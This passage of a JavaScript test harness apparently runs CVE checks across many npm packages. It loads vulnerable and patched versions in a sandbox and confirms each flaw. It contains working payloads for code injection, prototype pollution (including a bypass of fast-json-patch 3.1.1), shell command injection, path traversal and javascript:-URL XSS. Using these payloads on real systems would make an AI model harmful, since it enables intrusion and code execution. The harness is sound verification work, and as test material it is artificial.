      const v = runVer(this.bundles[0]);
      const p = runVer(this.bundles[1]);
      if (!v.stderr.includes(':+CVE_2021_42740_RCE+:') || v.stdout === payload) {
        return 'shell-quote 1.7.2 did not execute nested backtick command substitution in /bin/sh: ' + JSON.stringify(v);
      }
      if (p.status !== 0 || p.stderr !== '' || p.stdout !== payload) {
        return 'shell-quote 1.7.3 did not escape backtick payload cleanly in /bin/sh: ' + JSON.stringify(p);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-json-ptr',
    bundles: [
      'cve-ab/json-ptr-2.0.0.js', 'cve-ab/json-ptr-2.0.0-pointer.js',
      'cve-ab/json-ptr-2.0.0-types.js', 'cve-ab/json-ptr-2.0.0-util.js',
      'cve-ab/json-ptr-2.1.0.js', 'cve-ab/json-ptr-2.1.0-pointer.js',
      'cve-ab/json-ptr-2.1.0-types.js', 'cve-ab/json-ptr-2.1.0-util.js',
      'cve-ab/tslib-1.14.1.js',
    ],
    run(cacheDir) {
      const payload = "/']),(globalThis.__jsonPtrPwn='PWNED'),({}['";
      const tslib = fs.readFileSync(path.join(cacheDir, 'cve-ab/tslib-1.14.1.js'), 'utf8');
      const runVer = (ver) => {
        const ctx = vm.createContext({ console });
        const modules = {
          tslib,
          './types': fs.readFileSync(path.join(cacheDir, `cve-ab/json-ptr-${ver}-types.js`), 'utf8'),
          './util': fs.readFileSync(path.join(cacheDir, `cve-ab/json-ptr-${ver}-util.js`), 'utf8'),
          './pointer': fs.readFileSync(path.join(cacheDir, `cve-ab/json-ptr-${ver}-pointer.js`), 'utf8'),
          'json-ptr': fs.readFileSync(path.join(cacheDir, `cve-ab/json-ptr-${ver}.js`), 'utf8'),
        };
        return vm.runInContext(`
          const srcs = ${JSON.stringify(modules)};
          const cache = Object.create(null);
          function req(id) {
            if (cache[id]) return cache[id].exports;
            const m = { exports: {} };
            cache[id] = m;
            new Function('require', 'module', 'exports', srcs[id])(req, m, m.exports);
            return m.exports;
          }
          const { JsonPointer } = req('json-ptr');
          JsonPointer.get({ a: 1 }, ${JSON.stringify(payload)});
          globalThis.__jsonPtrPwn || null;
        `, ctx, { timeout: 3000 });
      };
      const v = runVer('2.0.0');
      const p = runVer('2.1.0');
      if (v !== 'PWNED') {
        return 'json-ptr 2.0.0 did not execute injected code in compilePointerDereference: ' + JSON.stringify(v);
      }
      if (p !== null) {
        return 'json-ptr 2.1.0 unexpectedly executed injected code in V8: ' + JSON.stringify(p);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-merge-deep',
    bundles: [
      'cve-ab/merge-deep-3.0.2.js', 'cve-ab/merge-deep-3.0.3.js',
      'cve-ab/arr-union-3.1.0.js', 'cve-ab/clone-deep-4.0.1.js',
      'cve-ab/shallow-clone-3.0.1.js', 'cve-ab/kind-of-6.0.3.js',
      'cve-ab/is-plain-object-2.0.4.js', 'cve-ab/isobject-3.0.1.js',
    ],
    run(cacheDir) {
      const shared = {
        'isobject': fs.readFileSync(path.join(cacheDir, 'cve-ab/isobject-3.0.1.js'), 'utf8'),
        'is-plain-object': fs.readFileSync(path.join(cacheDir, 'cve-ab/is-plain-object-2.0.4.js'), 'utf8'),
        'kind-of': fs.readFileSync(path.join(cacheDir, 'cve-ab/kind-of-6.0.3.js'), 'utf8'),
        'shallow-clone': fs.readFileSync(path.join(cacheDir, 'cve-ab/shallow-clone-3.0.1.js'), 'utf8'),
        'clone-deep': fs.readFileSync(path.join(cacheDir, 'cve-ab/clone-deep-4.0.1.js'), 'utf8'),
        'arr-union': fs.readFileSync(path.join(cacheDir, 'cve-ab/arr-union-3.1.0.js'), 'utf8'),
      };
      const runVer = (ver) => {
        const mods = Object.assign({}, shared, {
          'merge-deep': fs.readFileSync(path.join(cacheDir, `cve-ab/merge-deep-${ver}.js`), 'utf8'),
        });
        const ctx = vm.createContext({});
        return vm.runInContext(`
          const srcs = ${JSON.stringify(mods)};
          const cache = Object.create(null);
          function req(id) {
            if (cache[id]) return cache[id].exports;
            const m = { exports: {} };
            cache[id] = m;
            new Function('require', 'module', 'exports', srcs[id])(req, m, m.exports);
            return m.exports;
          }
          const merge = req('merge-deep');
          try {
            merge({}, JSON.parse('{"constructor":{"prototype":{"shellCmd":"id"}}}'));
          } catch (e) {}
          const cfg = {};
          cfg.shellCmd || null;
        `, ctx, { timeout: 3000 });
      };
      const v = runVer('3.0.2');
      const p = runVer('3.0.3');
      if (v !== 'id') {
        return 'merge-deep 3.0.2 did not pollute Object.prototype.shellCmd via constructor.prototype: ' + JSON.stringify(v);
      }
      if (p !== null) {
        return 'merge-deep 3.0.3 unexpectedly polluted Object.prototype.shellCmd in V8: ' + JSON.stringify(p);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-undefsafe',
    bundles: ['cve-ab/undefsafe-2.0.2.js', 'cve-ab/undefsafe-2.0.3.js'],
    run(cacheDir) {
      const runVer = (ver) => {
        const src = fs.readFileSync(path.join(cacheDir, `cve-ab/undefsafe-${ver}.js`), 'utf8');
        const ctx = vm.createContext({});
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          const undefsafe = m.exports;
          try { undefsafe({}, '__proto__.shellCmd', 'id'); } catch (e) {}
          const cfg = {};
          cfg.shellCmd || null;
        `, ctx, { timeout: 3000 });
      };
      const v = runVer('2.0.2');
      const p = runVer('2.0.3');
      if (v !== 'id') {
        return 'undefsafe 2.0.2 did not pollute Object.prototype.shellCmd in V8: ' + JSON.stringify(v);
      }
      if (p !== null) {
        return 'undefsafe 2.0.3 unexpectedly polluted Object.prototype.shellCmd in V8: ' + JSON.stringify(p);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-ejs-3.1.10-proto',
    bundles: [
      'cve-ab/ejs-3.1.9.js', 'cve-ab/ejs-3.1.9-utils.js',
      'cve-ab/ejs-3.1.10.js', 'cve-ab/ejs-3.1.10-utils.js',
    ],
    run(cacheDir) {
      const runVer = (ver) => {
        const ejsSrc = fs.readFileSync(path.join(cacheDir, `cve-ab/ejs-${ver}.js`), 'utf8');
        const utilsSrc = fs.readFileSync(path.join(cacheDir, `cve-ab/ejs-${ver}-utils.js`), 'utf8');
        const ctx = vm.createContext({});
        return vm.runInContext(`
          globalThis.__ejsProtoPwn = null;
          const files = {
            './utils': ${JSON.stringify(utilsSrc)},
            '../package.json': JSON.stringify({ name: 'ejs', version: ${JSON.stringify(ver)} }),
          };
          function req(id) {
            if (id === 'fs') return { readFileSync: () => '', existsSync: () => false };
            if (id === 'path') return { resolve: (...a) => a.join('/'), dirname: (s) => s, extname: () => '.ejs', join: (...a) => a.join('/') };
            if (id === '../package.json') return JSON.parse(files[id]);
            if (files[id]) {
              const m = { exports: {} };
              new Function('require', 'module', 'exports', files[id])(req, m, m.exports);
              return m.exports;
            }
            throw new Error('unexpected require: ' + id);
          }
          const m = { exports: {} };
          new Function('require', 'module', 'exports', ${JSON.stringify(ejsSrc)})(req, m, m.exports);
          Object.prototype.escapeFunction = "1;globalThis.__ejsProtoPwn='PWNED';//";
          Object.prototype.client = true;
          let rendered = null;
          try {
            rendered = m.exports.render('<p><%= name %></p>', { name: 'world' }, {});
          } catch (e) {}
          ({ pwn: globalThis.__ejsProtoPwn, rendered });
        `, ctx, { timeout: 3000 });
      };
      const v = runVer('3.1.9');
      const p = runVer('3.1.10');
      if (v.pwn !== 'PWNED') {
        return 'ejs 3.1.9 did not execute polluted Object.prototype.escapeFunction in V8: ' + JSON.stringify(v);
      }
      if (p.pwn !== null || p.rendered !== '<p>world</p>') {
        return 'ejs 3.1.10 did not block Object.prototype.escapeFunction or failed to render in V8: ' + JSON.stringify(p);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-fast-json-patch',
    bundles: [
      'cve-ab/fast-json-patch-3.0.0-1.js', 'cve-ab/fast-json-patch-3.0.0-1-helpers.js',
      'cve-ab/fast-json-patch-3.1.1.js', 'cve-ab/fast-json-patch-3.1.1-helpers.js',
    ],
    run(cacheDir) {
      const runPatch = (ver, ops) => {
        const coreSrc = fs.readFileSync(path.join(cacheDir, `cve-ab/fast-json-patch-${ver}.js`), 'utf8');
        const helpersSrc = fs.readFileSync(path.join(cacheDir, `cve-ab/fast-json-patch-${ver}-helpers.js`), 'utf8');
        const ctx = vm.createContext({});
        return vm.runInContext(`
          const files = { './helpers.js': ${JSON.stringify(helpersSrc)} };
          function req(id) {
            if (files[id]) {
              const m = { exports: {} };
              new Function('require', 'module', 'exports', files[id])(req, m, m.exports);
              return m.exports;
            }
            throw new Error('unexpected require: ' + id);
          }
          const m = { exports: {} };
          new Function('require', 'module', 'exports', ${JSON.stringify(coreSrc)})(req, m, m.exports);
          let err = null;
          try {
            m.exports.applyPatch({}, ${JSON.stringify(ops)});
          } catch (e) { err = String(e); }
          const cfg = {};
          ({ shellCmd: cfg.shellCmd || null, fnCallIsFn: Function.prototype.call === Function, err });
        `, ctx, { timeout: 3000 });
      };
      const singleAdd = [{ op: 'add', path: '/constructor/prototype/shellCmd', value: 'id' }];
      const v = runPatch('3.0.0-1', singleAdd);
      const p = runPatch('3.1.1', singleAdd);
      const bypassObj = runPatch('3.1.1', [
        { op: 'move', from: '/constructor', path: '/c' },
        { op: 'add', path: '/c/prototype/shellCmd', value: 'id' },
      ]);
      const bypassFnCall = runPatch('3.1.1', [
        { op: 'move', from: '/constructor/constructor', path: '/f' },
        { op: 'move', from: '/f/prototype', path: '/fp' },
        { op: 'move', from: '/f', path: '/fp/call' },
      ]);
      if (v.shellCmd !== 'id') {
        return 'fast-json-patch 3.0.0-1 did not pollute Object.prototype.shellCmd via constructor/prototype: ' + JSON.stringify(v);
      }
      if (p.shellCmd !== null || !p.err || !p.err.includes('TypeError')) {
        return 'fast-json-patch 3.1.1 did not block single-add constructor/prototype in V8: ' + JSON.stringify(p);
      }
      if (bypassObj.shellCmd !== 'id') {
        return 'fast-json-patch 3.1.1 multi-op move bypass did not pollute Object.prototype in V8: ' + JSON.stringify(bypassObj);
      }
      if (!bypassFnCall.fnCallIsFn) {
        return 'fast-json-patch 3.1.1 multi-op move bypass did not overwrite Function.prototype.call in V8: ' + JSON.stringify(bypassFnCall);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-squirrelly',
    bundles: ['cve-ab/squirrelly-8.0.8.js', 'cve-ab/squirrelly-9.0.0.js'],
    run(cacheDir) {
      const runVer = (file) => {
        const src = fs.readFileSync(path.join(cacheDir, file), 'utf8');
        let pwned = false;
        const fakeFs = {
          readFileSync: () => 'Hi {{it.name}}!',
          readFile: (p, enc, cb) => cb(null, 'Hi {{it.name}}!'),
        };
        const mod = { exports: {} };
        const ctx = vm.createContext({
          module: mod,
          exports: mod.exports,
          console: { log() {}, warn() {}, error() {} },
          Buffer,
          process: { cwd: () => '/' },
          __pwn: () => { pwned = true; return ''; },
          require: (id) => {
            if (id === 'fs') return fakeFs;
            if (id === 'path') return path;
            throw new Error('unexpected require: ' + id);
          },
        });
        vm.runInContext(src, ctx, { filename: file, timeout: 2000 });
        let rendered = null;
        let err = null;
        mod.exports.renderFile(
          'views/index.sqrl',
          { name: 'world', settings: { 'view options': { defaultFilter: "e')(__pwn()||'')+c.l('F','e" } } },
          (e, out) => { err = e; rendered = out; }
        );
        return { pwned, rendered, err: err && String(err) };
      };
      const v = runVer('cve-ab/squirrelly-8.0.8.js');
      const p = runVer('cve-ab/squirrelly-9.0.0.js');
      if (!v.pwned || v.err) return 'squirrelly 8.0.8 did not execute defaultFilter payload in V8: ' + JSON.stringify(v);
      if (p.pwned || p.rendered !== 'Hi world!' || p.err) return 'squirrelly 9.0.0 did not block view options payload in V8: ' + JSON.stringify(p);
      return null;
    },
  },
  {
    id: 'oracle-cve-sanitize-filename',
    bundles: [
      'cve-ab/sanitize-filename-1.6.3.js',
      'cve-ab/truncate-utf8-bytes-1.0.2.js',
      'cve-ab/utf8-byte-length-1.0.4.js',
    ],
    run(cacheDir) {
      const loadCjs = (file, req) => {
        const src = fs.readFileSync(path.join(cacheDir, file), 'utf8');
        const m = { exports: {} };
        const ctx = vm.createContext({ module: m, exports: m.exports, require: req, Buffer });
        vm.runInContext(src, ctx, { filename: file, timeout: 2000 });
        return m.exports;
      };
      const getLen = loadCjs('cve-ab/utf8-byte-length-1.0.4.js', () => { throw new Error('unexpected'); });
      const truncCore = loadCjs('cve-ab/truncate-utf8-bytes-1.0.2.js', () => { throw new Error('unexpected'); });
      const trunc = truncCore.bind(null, getLen);
      const sanitize = loadCjs('cve-ab/sanitize-filename-1.6.3.js', (id) => {
        if (id === 'truncate-utf8-bytes') return trunc;
        throw new Error('unexpected require: ' + id);
      });
      const htmlOut = sanitize('<img src=x onerror="alert(1)">');
      if (/[<>"]/.test(htmlOut)) return 'sanitize-filename 1.6.3 failed to strip HTML chars in V8: ' + JSON.stringify(htmlOut);
      const urlOut = sanitize('javascript:alert(1)');
      if (urlOut.includes(':')) return 'sanitize-filename 1.6.3 failed to strip colon in V8: ' + JSON.stringify(urlOut);
      const cmdOut = sanitize('$(id);touch /tmp/pwn');
      if (!cmdOut.includes('$(id);')) return 'sanitize-filename 1.6.3 unexpectedly stripped shell metacharacters in V8: ' + JSON.stringify(cmdOut);
      return null;
    },
  },
  {
    id: 'oracle-cve-url-parse',
    bundles: [
      'cve-ab/url-parse-1.5.7.js',
      'cve-ab/url-parse-1.5.10.js',
      'cve-ab/requires-port-1.0.0.js',
      'cve-ab/querystringify-2.2.0.js',
    ],
    run(cacheDir) {
      const loadCjs = (file, req) => {
        const src = fs.readFileSync(path.join(cacheDir, file), 'utf8');
        const m = { exports: {} };
        const ctx = vm.createContext({ module: m, exports: m.exports, require: req, escape, unescape });
        vm.runInContext(src, ctx, { filename: file, timeout: 2000 });
        return m.exports;
      };
      const reqPort = loadCjs('cve-ab/requires-port-1.0.0.js', () => { throw new Error('unexpected'); });
      const qstr = loadCjs('cve-ab/querystringify-2.2.0.js', () => { throw new Error('unexpected'); });
      const loadUrlParse = (file) => loadCjs(file, (id) => {
        if (id === 'requires-port') return reqPort;
        if (id === 'querystringify') return qstr;
        throw new Error('unexpected require: ' + id);
      });
      const UP7 = loadUrlParse('cve-ab/url-parse-1.5.7.js');
      const UP10 = loadUrlParse('cve-ab/url-parse-1.5.10.js');
      const raw = '\x01javascript:alert(1)';
      const vBase = new UP7(raw, 'https://trusted.example');
      const pBase = new UP10(raw, 'https://trusted.example');
      const vNoBase = new UP7(raw, {});
      const pNoBase = new UP10(raw, {});
      if (vBase.protocol !== 'https:' || vBase.hostname !== 'trusted.example') {
        return 'url-parse 1.5.7 did not misparse leading C0 URL with base in V8: ' + JSON.stringify({ protocol: vBase.protocol, hostname: vBase.hostname });
      }
      if (new URL(raw, 'https://trusted.example').protocol !== 'javascript:') {
        return 'WHATWG URL did not strip leading C0 control char into javascript: protocol';
      }
      if (pBase.protocol !== 'javascript:') {
        return 'url-parse 1.5.10 did not extract javascript: protocol with base in V8: ' + JSON.stringify(pBase.protocol);
      }
      if (vNoBase.protocol !== '' || new URL(vNoBase.href).protocol !== 'javascript:') {
        return 'url-parse 1.5.7 without base did not leave empty protocol with javascript: href in V8: ' + JSON.stringify({ protocol: vNoBase.protocol, href: vNoBase.href });
      }
      if (pNoBase.protocol !== 'javascript:') {
        return 'url-parse 1.5.10 without base did not extract javascript: protocol in V8: ' + JSON.stringify(pNoBase.protocol);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-browser-url-parse-umd',
    bundles: [
      'cve-ab/url-parse-1.5.7.umd.js',
      'cve-ab/url-parse-1.5.10.umd.js',
    ],
    run(cacheDir) {
      const loadUmd = (file) => {
        const src = fs.readFileSync(path.join(cacheDir, file), 'utf8');
        const win = { location: { href: 'https://trusted.example/' }, escape, unescape };
        win.window = win;
        win.self = win;
        const ctx = vm.createContext(win);
        vm.runInContext(src, ctx, { filename: file, timeout: 2000 });
        return ctx.URLParse;
      };
      const UP7 = loadUmd('cve-ab/url-parse-1.5.7.umd.js');
      const UP10 = loadUmd('cve-ab/url-parse-1.5.10.umd.js');
      const raw = '\x01javascript:alert(1)';
      const v = new UP7(raw, 'https://trusted.example');
      const p = new UP10(raw, 'https://trusted.example');
      if (v.protocol !== 'https:' || v.hostname !== 'trusted.example') {
        return 'url-parse 1.5.7 UMD did not misparse leading C0 URL in V8: ' + JSON.stringify({ protocol: v.protocol, hostname: v.hostname });
      }
      if (p.protocol !== 'javascript:') {
        return 'url-parse 1.5.10 UMD did not detect javascript: protocol in V8: ' + JSON.stringify(p.protocol);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-ansi-up',
    bundles: [
      'cve-ab/ansi_up-4.0.4.js',
      'cve-ab/ansi_up-5.0.0.js',
    ],
    run(cacheDir) {
      const loadAnsiUp = (file) => {
        const src = fs.readFileSync(path.join(cacheDir, file), 'utf8');
        const ctx = vm.createContext({});
        vm.runInContext(src, ctx, { filename: file, timeout: 2000 });
        return new ctx.AnsiUp();
      };
      const v = loadAnsiUp('cve-ab/ansi_up-4.0.4.js');
      const p = loadAnsiUp('cve-ab/ansi_up-5.0.0.js');
      const payload = '" onmouseover="alert(1)';
      const vOut = v.escape_txt_for_html(payload);
      const pOut = p.escape_txt_for_html(payload);
      if (vOut.indexOf('"') === -1) {
        return 'ansi_up 4.0.4 unexpectedly escaped double quotes in V8: ' + JSON.stringify(vOut);
      }
      if (pOut.indexOf('"') !== -1 || pOut.indexOf('&quot;') === -1) {
        return 'ansi_up 5.0.0 did not escape double quotes to &quot; in V8: ' + JSON.stringify(pOut);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-node-sirv',
    bundles: [
      'cve-ab/sirv-3.0.1.js',
      'cve-ab/sirv-3.0.2.js',
      'cve-ab/polka-url-1.0.0-next.25.js',
      'cve-ab/totalist-3.0.1-sync.js',
      'cve-ab/mrmime-2.0.1.js',
    ],
    run(cacheDir) {
      const posixPath = require('path').posix;
      const loadCjs = (file, req) => {
        const src = fs.readFileSync(path.join(cacheDir, file), 'utf8');
        const m = { exports: {} };
        const ctx = vm.createContext({ module: m, exports: m.exports, require: req, Buffer, console });
        vm.runInContext(src, ctx, { filename: file, timeout: 2000 });
        return m.exports;
      };
      const nodeQs = require('querystring');
      const polkaUrl = loadCjs('cve-ab/polka-url-1.0.0-next.25.js', (id) => {
        if (id === 'querystring' || id === 'node:querystring') return nodeQs;
        throw new Error('unexpected require: ' + id);
      });
      const mrmime = loadCjs('cve-ab/mrmime-2.0.1.js', () => { throw new Error('unexpected'); });
      const runSirv = (sirvFile) => {
        const readPaths = [];
        const fakeFs = {
          existsSync: (p) => p === '/srv/public-secret/key',
          statSync: () => ({ isDirectory: () => false, size: 6, mtime: new Date(0) }),
          readdirSync: () => [],
          createReadStream: (p) => { readPaths.push(p); return { pipe() {} }; },
        };
        const totalistSync = loadCjs('cve-ab/totalist-3.0.1-sync.js', (id) => {
          if (id === 'fs' || id === 'node:fs') return fakeFs;
          if (id === 'path' || id === 'node:path') return posixPath;
          throw new Error('unexpected require: ' + id);
        });
        const sirv = loadCjs(sirvFile, (id) => {
          if (id === 'node:fs' || id === 'fs') return fakeFs;
          if (id === 'node:path' || id === 'path') return posixPath;
          if (id === '@polka/url') return polkaUrl;
          if (id === 'totalist/sync') return totalistSync;
          if (id === 'mrmime') return mrmime;
          throw new Error('unexpected require: ' + id);
        });
        const mw = sirv('/srv/public', { dev: true });
        let calledNext = false;
        const req = { url: '/../public-secret/key', headers: {} };
        const res = { getHeader() {}, writeHead() {}, setHeader() {}, end() {} };
        mw(req, res, () => { calledNext = true; });
        return { readPaths, calledNext };
      };
      const v = runSirv('cve-ab/sirv-3.0.1.js');
      const p = runSirv('cve-ab/sirv-3.0.2.js');
      if (v.readPaths[0] !== '/srv/public-secret/key') {
        return 'sirv 3.0.1 did not traverse into sibling directory /srv/public-secret/key in V8: ' + JSON.stringify(v);
      }
      if (p.readPaths.length !== 0 || !p.calledNext) {
        return 'sirv 3.0.2 did not block sibling-directory traversal in V8: ' + JSON.stringify(p);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-browser-urijs',
    bundles: [
      'cve-ab/urijs-1.19.8.min.js',
      'cve-ab/urijs-1.19.11.min.js',
    ],
    run(cacheDir) {
      const loadUri = (file) => {
        const src = fs.readFileSync(path.join(cacheDir, file), 'utf8');
        const ctx = vm.createContext({ console });
        vm.runInContext(src, ctx, { filename: file, timeout: 2000 });
        return ctx.URI;
      };
      const URI8 = loadUri('cve-ab/urijs-1.19.8.min.js');
      const URI11 = loadUri('cve-ab/urijs-1.19.11.min.js');
      const raw = '\x01javascript:alert(1)';
      const v = URI8(raw);
      const p = URI11(raw);
      if (v.protocol() !== '') {
        return 'urijs 1.19.8 did not leave empty protocol on leading C0 URL in V8: ' + JSON.stringify(v.protocol());
      }
      if (p.protocol() !== 'javascript') {
        return 'urijs 1.19.11 did not extract javascript protocol in V8: ' + JSON.stringify(p.protocol());
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-node-systeminformation',
    bundles: [
      'cve-ab/systeminformation-5.2.6-internet.js',
      'cve-ab/systeminformation-5.2.6-util.js',
      'cve-ab/systeminformation-5.3.1-internet.js',
      'cve-ab/systeminformation-5.3.1-util.js',
    ],
    run(cacheDir) {
      const runVer = (ver) => {
        const cmds = [];
        const load = (rel, reqMap) => {
          const m = { exports: {} };
          const ctx = vm.createContext({
            module: m, exports: m.exports,
            require: (id) => reqMap[id] || require(id),
            process: { platform: 'linux', env: {}, nextTick: (fn) => fn() },
            Buffer, console, setTimeout, Promise, URL,
          });
          vm.runInContext(fs.readFileSync(path.join(cacheDir, rel), 'utf8'), ctx, { filename: rel, timeout: 2000 });
          return m.exports;
        };
        const fakeCp = {
          exec: (cmd, opts, cb) => {
            cmds.push(String(cmd));
            const fn = typeof opts === 'function' ? opts : cb;
            if (fn) fn(null, '', '');
          },
        };
        const utilMod = load('cve-ab/systeminformation-' + ver + '-util.js', { child_process: fakeCp });
        const inetMod = load('cve-ab/systeminformation-' + ver + '-internet.js', { child_process: fakeCp, './util': utilMod });
        inetMod.inetChecksite(['https://example.com;id'], () => {});
        return cmds;
      };
      const vCmds = runVer('5.2.6');
      const pCmds = runVer('5.3.1');
      if (!vCmds.some(c => c.includes(';id'))) {
        return 'systeminformation 5.2.6 did not pass ;id into child_process.exec in V8: ' + JSON.stringify(vCmds);
      }
      if (pCmds.length !== 0) {
        return 'systeminformation 5.3.1 unexpectedly invoked child_process.exec on array arg in V8: ' + JSON.stringify(pCmds);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-node-ip',
    bundles: [
      'cve-ab/ip-2.0.0.js',
      'cve-ab/ip-2.0.1.js',
    ],
    run(cacheDir) {
      const loadIp = (rel) => {
        const m = { exports: {} };
        const ctx = vm.createContext({ module: m, exports: m.exports, require, Buffer, console });
        vm.runInContext(fs.readFileSync(path.join(cacheDir, rel), 'utf8'), ctx, { filename: rel, timeout: 2000 });
        return m.exports;
      };
      const ip200 = loadIp('cve-ab/ip-2.0.0.js');
      const ip201 = loadIp('cve-ab/ip-2.0.1.js');
      if (ip200.isPublic('0177.0.0.1') !== true) {
        return 'ip 2.0.0 did not classify octal loopback 0177.0.0.1 as public in V8';
      }
      if (ip201.isPublic('0177.0.0.1') !== false) {
        return 'ip 2.0.1 did not reject octal loopback 0177.0.0.1 as non-public in V8';
      }
      if (ip201.isPublic('8.8.8.8') !== true) {
        return 'ip 2.0.1 rejected valid public IP 8.8.8.8 in V8';
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-browser-validator',
    bundles: [
      'cve-ab/validator-13.15.15.min.js',
      'cve-ab/validator-13.15.20.min.js',
    ],
    run(cacheDir) {
      const loadVal = (rel) => {
        const ctx = vm.createContext({ console });
        vm.runInContext(fs.readFileSync(path.join(cacheDir, rel), 'utf8'), ctx, { filename: rel, timeout: 2000 });
        return ctx.validator;
      };
      const v15 = loadVal('cve-ab/validator-13.15.15.min.js');
      const v20 = loadVal('cve-ab/validator-13.15.20.min.js');
      const payload = 'javascript:alert(1)@example.com';
      if (v15.isURL(payload) !== true) {
        return 'validator 13.15.15 did not accept javascript:alert(1)@example.com in V8';
      }
      if (v20.isURL(payload) !== false) {
        return 'validator 13.15.20 did not reject javascript:alert(1)@example.com in V8';
      }
      if (v20.isURL('https://example.com/a') !== true) {
        return 'validator 13.15.20 rejected valid https URL in V8';
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-node-send',
    bundles: [
      'cve-ab/send-0.18.0.js',
      'cve-ab/send-0.19.0.js',
      'cve-ab/send-deps/http-errors/index.js',
      'cve-ab/send-deps/depd/index.js',
      'cve-ab/send-deps/escape-html/index.js',
      'cve-ab/send-deps/encodeurl/index.js',
    ],
    run(cacheDir) {
      const depsRoot = path.join(cacheDir, 'cve-ab', 'send-deps');
      const runSend = (rel) => {
        const bodies = [];
        const fakeFs = {
          stat: (p, cb) => cb(null, { isDirectory: () => true, size: 0, mtime: new Date(0) }),
          createReadStream: () => { throw new Error('unexpected stream'); },
        };
        const cache = Object.create(null);
        const builtins = {
          fs: fakeFs, path: path.posix, stream: require('stream'), util: require('util'),
          events: require('events'), crypto: require('crypto'), os: require('os'),
          tty: require('tty'), url: require('url'), zlib: require('zlib'),
        };
        const resolveFile = (baseDir, id) => {
          if (id.startsWith('.') || id.startsWith('/')) {
            const cand = path.resolve(baseDir, id);
            if (fs.existsSync(cand) && fs.statSync(cand).isFile()) return cand;
            if (fs.existsSync(cand + '.js')) return cand + '.js';
            if (fs.existsSync(cand + '.json')) return cand + '.json';
            if (fs.existsSync(path.join(cand, 'index.js'))) return path.join(cand, 'index.js');
            throw new Error('cannot resolve relative ' + id + ' from ' + baseDir);
          }
          const pkgDir = path.join(depsRoot, id);
          if (fs.existsSync(path.join(pkgDir, 'package.json'))) {
            const pj = JSON.parse(fs.readFileSync(path.join(pkgDir, 'package.json'), 'utf8'));
            const main = pj.main || 'index.js';
            return resolveFile(pkgDir, main.startsWith('.') ? main : './' + main);
          }
          if (fs.existsSync(pkgDir + '.js')) return pkgDir + '.js';
          if (fs.existsSync(path.join(pkgDir, 'index.js'))) return path.join(pkgDir, 'index.js');
          throw new Error('cannot resolve pkg ' + id);
        };
        const ctx = vm.createContext({ Buffer, console, process, setTimeout, clearTimeout, URL, Uint8Array });
        const loadMod = (filePath) => {
          if (cache[filePath]) return cache[filePath].exports;
          if (filePath.endsWith('.json')) {
            const v = JSON.parse(fs.readFileSync(filePath, 'utf8'));
            cache[filePath] = { exports: v };
            return v;
          }
          const m = { exports: {} };
          cache[filePath] = m;
          const dir = path.dirname(filePath);
          const localReq = (id) => builtins[id] || loadMod(resolveFile(dir, id));
          const wrapped = '(function(exports, require, module, __filename, __dirname){\n' + fs.readFileSync(filePath, 'utf8') + '\n})';
          const fn = vm.runInContext(wrapped, ctx, { filename: filePath, timeout: 2000 });
          fn(m.exports, localReq, m, filePath, dir);
          return m.exports;
        };
        const send = loadMod(path.join(cacheDir, rel));
        const req = { url: 'javascript:alert(1)', headers: {} };
        const res = {
          headers: {},
          setHeader(k, v) { this.headers[k] = v; },
          getHeader(k) { return this.headers[k]; },
          end(b) { bodies.push(String(b)); },
        };
        send(req, 'javascript:alert(1)', { root: '/srv/public' }).pipe(res);
        return bodies[0] || '';
      };
      const htmlVuln = runSend('cve-ab/send-0.18.0.js');
      const htmlPatch = runSend('cve-ab/send-0.19.0.js');
      if (!htmlVuln.includes('<a href="javascript:alert(1)/">')) {
        return 'send 0.18.0 did not render clickable <a href="javascript:..."> redirect in V8: ' + JSON.stringify(htmlVuln);
      }
      if (htmlPatch.includes('<a href=')) {
        return 'send 0.19.0 still rendered <a href=...> redirect in V8: ' + JSON.stringify(htmlPatch);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-node-serve-static',
    bundles: [
      'cve-ab/serve-static-1.15.0.js',
      'cve-ab/serve-static-1.16.0.js',
      'cve-ab/send-0.19.0.js',
      'cve-ab/parseurl-1.3.3.js',
      'cve-ab/send-deps/http-errors/index.js',
      'cve-ab/send-deps/depd/index.js',
      'cve-ab/send-deps/escape-html/index.js',
      'cve-ab/send-deps/encodeurl/index.js',
    ],
    run(cacheDir) {
      const depsRoot = path.join(cacheDir, 'cve-ab', 'send-deps');
      const runServeStatic = (rel) => {
        const bodies = [];
        const fakeFs = {
          stat: (p, cb) => cb(null, { isDirectory: () => true, size: 0, mtime: new Date(0) }),
          createReadStream: () => { throw new Error('unexpected stream'); },
        };
        const cache = Object.create(null);
        const builtins = {
          fs: fakeFs, path: path.posix, stream: require('stream'), util: require('util'),
          events: require('events'), crypto: require('crypto'), os: require('os'),
          tty: require('tty'), url: require('url'), zlib: require('zlib'),
        };
        const extraPkgs = {
          send: path.join(cacheDir, 'cve-ab/send-0.19.0.js'),
          parseurl: path.join(cacheDir, 'cve-ab/parseurl-1.3.3.js'),
        };
        const resolveFile = (baseDir, id) => {
          if (Object.prototype.hasOwnProperty.call(extraPkgs, id)) return extraPkgs[id];
          if (id.startsWith('.') || id.startsWith('/')) {
            const cand = path.resolve(baseDir, id);
            if (fs.existsSync(cand) && fs.statSync(cand).isFile()) return cand;
            if (fs.existsSync(cand + '.js')) return cand + '.js';
            if (fs.existsSync(cand + '.json')) return cand + '.json';
            if (fs.existsSync(path.join(cand, 'index.js'))) return path.join(cand, 'index.js');
            throw new Error('cannot resolve relative ' + id + ' from ' + baseDir);
          }
          const pkgDir = path.join(depsRoot, id);
          if (fs.existsSync(path.join(pkgDir, 'package.json'))) {
            const pj = JSON.parse(fs.readFileSync(path.join(pkgDir, 'package.json'), 'utf8'));
            const main = pj.main || 'index.js';
            return resolveFile(pkgDir, main.startsWith('.') ? main : './' + main);
          }
